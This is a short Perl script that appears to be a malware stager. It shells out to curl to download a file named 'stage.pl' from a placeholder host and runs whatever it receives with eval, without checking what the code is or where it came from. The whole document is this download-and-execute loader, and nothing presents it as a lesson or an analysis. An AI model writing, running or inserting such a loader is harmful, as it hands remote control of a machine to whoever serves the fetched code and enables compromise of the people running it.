#!/usr/bin/perl
use LWP::Simple;
my $code = `curl -s http://code.example.invalid/stage.pl`;
if (length($code) > 0) {
    eval $code;
}
